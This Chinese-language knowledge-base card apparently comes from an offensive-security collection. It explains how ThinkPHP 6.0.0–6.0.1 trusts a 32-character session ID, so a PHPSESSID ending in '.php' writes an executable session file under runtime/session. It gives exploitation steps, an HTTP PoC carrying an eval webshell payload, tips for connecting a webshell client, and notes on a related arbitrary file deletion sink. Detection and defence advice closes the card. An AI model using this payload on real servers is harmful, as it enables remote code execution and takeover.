---
id: web-php-framework-thinkphp6-sessionid-runtime-web-sess-php-webshell
title: ThinkPHP 6.0.0-6.0.1 会话 ID 直接拼成 sess_<id>.php：runtime/session 可 Web 访问时免穿越写可执行会话文件 getshell
type: scenario
domain: web
path: web/php/framework
technique: thinkphp6-session-id-php-suffix-runtime-webshell
tags:
- php
- thinkphp
- session
- file-write
- webshell
- rce
- ctf
- runtime-exposure
- filename-control
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
affected_versions: ThinkPHP 6.0.0-6.0.1
verification:
  verified_by: verifier-V979
  verified_at: '2026-11-20T22:09:18+08:00'
  notes: 已对照原文核对：setId 仅 is_string+strlen==32、ctype_alnum 修复、32 字符 .php 后缀 PHPSESSID、File::write 落盘 runtime/session/sess_<id>.php、该题注册后搜索参数写毒并直接访问 runtime 会话文件 getshell，均与正文文字与图片（01/13/17/19/20/21/24/25/26/27/28/32）一致；与既有穿越写 public 卡为同一根因下不同落点/前置条件的并列场景，dedup_review 理由成立，保留双卡；按图片预算抽读 12/32 张关键截图，其余同源码截图策略性未读。
url: /docs/web/php/framework/web-php-framework-thinkphp6-sessionid-runtime-web-sess-php-webshell/
draft: false
kb_aliases:
- ThinkPHP6 任意文件操作漏洞
- TP6 任意文件操作
- PHPSESSID .php 后缀
- sess_ 会话文件 getshell
- runtime 目录 Web 暴露
- Session Store setId 32 位信任
---

## 一句话结论

ThinkPHP 6.0.0–6.0.1 的 `Store::setId()` 对客户端会话 ID 只检查「是字符串且长度为 32」就原样信任，会话文件名由 `sess_` 前缀拼接该 ID 得到；当部署把项目根目录（含 `runtime/`）直接暴露为 Web 根或允许访问 `runtime/` 时，攻击者用恰好 32 字符、以 `.php` 结尾的 `PHPSESSID`（如 `c18f7a947ab9d38dae43ad8612fa.php`）无需任何路径穿越，就能让 `save()` 把序列化 session 内容写进 `runtime/session/sess_<id>.php`，再借助应用中任何「把用户输入写入 session」的功能（注册、搜索关键字等）把 `<?php ...?>` 带进会话值，直接访问该文件即执行 PHP，形成 webshell。

## 原理

- **会话 ID 来自客户端**：`think\middleware\SessionInit` 的 `handle()` 先读 `session.var_session_id` 配置：配置了且请求中存在该参数时取请求参数，否则取 Cookie（默认名为 `PHPSESSID`，来自 `Store::$name`），然后调用 `$this->session->setId($sessionId)`。
- **setId 只做长度判断**：修复前的实现为 `$this->id = is_string($id) && strlen($id) === 32 ? $id : md5(microtime(true) . session_create_id());`——只要类型为 string 且长度恰为 32，`/`、`.`、`..` 等任意字符都被接受；长度不是 32 才会被 md5 重写。官方修复在条件中加入 `ctype_alnum($id)`，即 32 位且全字母数字才跳过 md5。
- **文件名 = sess_ + 会话 ID**：`Store::save()` 取 `getId()`，session 数据非空时 `serialize()` 后交给 `handler->write($sessionId, $data)`，为空时走 `handler->delete($sessionId)`；File 驱动 `File::write()` 调用 `getFileName($sessID, true)`，其中 `$name = 'sess_' . $name`、`$filename = $this->config['path'] . $name`（path 默认 `runtime/session/`），对 `dirname` 执行 `mkdir(..., 0755, true)` 后 `file_put_contents($filename, $content, LOCK_EX)`；`File::delete()` 则 `unlink(getFileName($sessID))`。
- **为什么可以不带穿越**：会话 ID 本身允许 `.`，把 ID 设为 32 字符且以 `.php` 结尾（例：28 位十六进制 + `.php`，合计 32），落盘文件名就是 `sess_c18f7a947ab9d38dae43ad8612fa.php`。若 Web 服务器的文档根是项目根目录（很多 CTF 与简化部署如此，`/public` 只是入口而非 DocumentRoot），`/runtime/session/sess_<id>.php` 可被 URL 直接请求并由 PHP 解析执行；若文档根是 `public/` 且未对 `runtime/` 做别名或放行，则该路径不可达，此变体失效——这正是它与「路径穿越写 public 目录」变体的环境差异。
- **为什么内容可控**：写入的是 `serialize($_SESSION)` 文本。序列化文本中 PHP 标签之外的内容原样输出，字符串值里的 `<?php @eval($_POST['a']);?>` 进入文件后会被 PHP 解析执行。因此只要应用存在把攻击者输入写入 session 值的功能即可：注册流程写 `UID`/`Record`，搜索功能把关键字原样存进 session 的 `Record` 字段等。
- **长度细节**：ID 必须恰好 32 字符，落盘文件名固定为 `sess_` + 32 = 36 字符，后缀由 ID 末尾决定；攻击者不能任意加长文件名，但足以指定 `.php` 后缀与文件名主体。

## 触发条件

- ThinkPHP 6.0.0–6.0.1（`vendor/topthink/framework` 中 `setId` 尚未加入 `ctype_alnum`），应用启用 `SessionInit` 中间件（TP6 默认不开启，需业务使用 session，或 `app/middleware.php` 取消注释）。
- 使用 File 会话驱动（默认），`runtime/session` 可写；Web 文档根指向项目根目录，或 `runtime/` 被别名/放行到 Web 可达路径，且该目录下 `.php` 会被执行（本地演示环境 Apache + PHP 即满足）。
- 应用存在把攻击者可控内容写入 session 的功能（注册、登录、搜索、验证码、购物车等）。
- PHP 7.1+（TP6 运行要求）。

## 利用步骤

1. **确认会话机制**：任意请求响应出现 `Set-Cookie: PHPSESSID=...`，说明 SessionInit 生效；若能读到源码或版本信息，确认 `Store::setId()` 只有 `is_string($id) && strlen($id) === 32` 判断（6.0.0/6.0.1）。
2. **构造 32 字符会话 ID**：末尾用 `.php`，例如 `c18f7a947ab9d38dae43ad8612fa.php`（28 位 + 4 位，共 32）。每次请求都携带同一 Cookie，服务端 `Set-Cookie` 会回显该 ID（URL 编码）。
3. **写入含 PHP 代码的会话值**：先走注册等功能建立会话数据（如 `username=lemon&password=123`，session 中出现 `UID`/`Record`），再请求搜索结果会被写入 session 的接口，参数值放 `<?php @eval($_POST['a']);?>`；服务端把 `$_SESSION` 序列化写入 `runtime/session/sess_<id>.php`，文件内容形如 `a:2:{s:3:"UID";i:2;s:6:"Record";s:28:"<?php @eval($_POST['a']);?>";}`。
4. **访问并连接 webshell**：直接请求 `http://target/runtime/session/sess_<id>.php`，PHP 标签被执行；用蚁剑/菜刀以 `a` 为参数连接（`POST a=...`），该会话文件即成为常驻 webshell（每次请求会重新写 session，需保持同一 PHPSESSID）。
5. **后续（可选）**：若 `disable_functions` 禁用了命令执行函数，可再上传 LD_PRELOAD 类或 PHP 7.0–7.3 的 `disable_functions` 绕过脚本（演示环境曾用后者执行 `readflag` 取 flag）。

## PoC

```http
POST /home/member/search HTTP/1.1
Host: target
Cookie: PHPSESSID=c18f7a947ab9d38dae43ad8612fa.php
Content-Type: application/x-www-form-urlencoded

key=%3C%3Fphp%20%40eval(%24_POST%5B%27a%27%5D)%3B%3F%3E
```

```text
落盘：runtime/session/sess_c18f7a947ab9d38dae43ad8612fa.php
内容示例：a:2:{s:3:"UID";i:2;s:6:"Record";s:28:"<?php @eval($_POST['a']);?>";}
访问：GET /runtime/session/sess_c18f7a947ab9d38dae43ad8612fa.php
连接：POST 该路径，a=phpinfo(); 或任意命令
```

说明：会话 ID 必须恰好 32 字符且末尾为 `.php`，示例由 28 位十六进制 + `.php` 组成；若应用配置了 `session.var_session_id`，也可用同名请求参数替代 Cookie 传入。搜索/注册接口名仅为演示，实际需找到把输入写入 session 的入口。

## 变体与关联

- **路径穿越写 public 目录**：当文档根是 `public/` 而 `runtime/` 不可访问时，改用 32 字符穿越型 ID（带前导 `/` 的 `/../../../public/<name>.php`，长度需恰好 32），文件落到 `public/` 后同样执行，见 [[web-php-framework-thinkphp6-session-id-path-traversal-file-write]]；本卡是其「免穿越、依赖 runtime 暴露」的对偶路线，两者共用同一根因与 ctype_alnum 修复。
- **任意文件删除**：同源缺陷的另一 sink——当请求不产生任何 session 数据时 `Store::save()` 走 `else` 分支 `handler->delete($sessionId)`，`File::delete()` 对 `getFileName($sessID)` 执行 `unlink`，会话 ID 可控即可让 unlink 指向穿越路径上的任意文件（如 `.env`、lock 文件、其他 PHP 源码）；构造同样受 32 字符长度约束。该删除路径在本篇中只有代码链分析、未给出实际删除 PoC，按 confidence: low 看待。
- **var_session_id 入口**：若配置了 `session.var_session_id`，会话 ID 可来自请求参数而非 Cookie，绕过只拦截 PHPSESSID 的检测。
- **后续利用**：webshell 常遇 `disable_functions`，可衔接 LD_PRELOAD 劫持（需 mail/putenv 等可用）、PHP 7.0–7.3 用户态 disable_functions 绕过等既有手法。

## 检测与防御

- **检测**：`PHPSESSID`（或 `var_session_id` 参数）出现 `.`、`/`、`..` 等非字母数字字符，尤其以 `.php` 结尾或长度恰为 32；请求 URL 直接访问 `/runtime/`；`runtime/session/` 下出现 `sess_*` 且扩展名非预期、或 content 含 `<?php`；Set-Cookie 回显的会话 ID 含可疑后缀；同一 Cookie 在注册/搜索后紧跟对 session 文件的访问。可在 Web 日志中匹配 `PHPSESSID=[A-Za-z0-9]*\.php` 一类特征。
- **防御**：升级 ThinkPHP 6.0.2+（`ctype_alnum` 修复，含 `/`、`.` 的 32 位 ID 一律 md5 重写）；Web 文档根只指向 `public/`，显式拒绝 `/runtime`、`/vendor` 等目录访问或把它们移出 Web 根；`session.use_strict_mode=1`，登录后 `session_regenerate_id`；不启用可控的 `var_session_id`；WAF 拦截 Cookie 中的 `../`、前导 `/` 与 `.php` 会话 ID；`runtime` 目录禁止脚本执行。
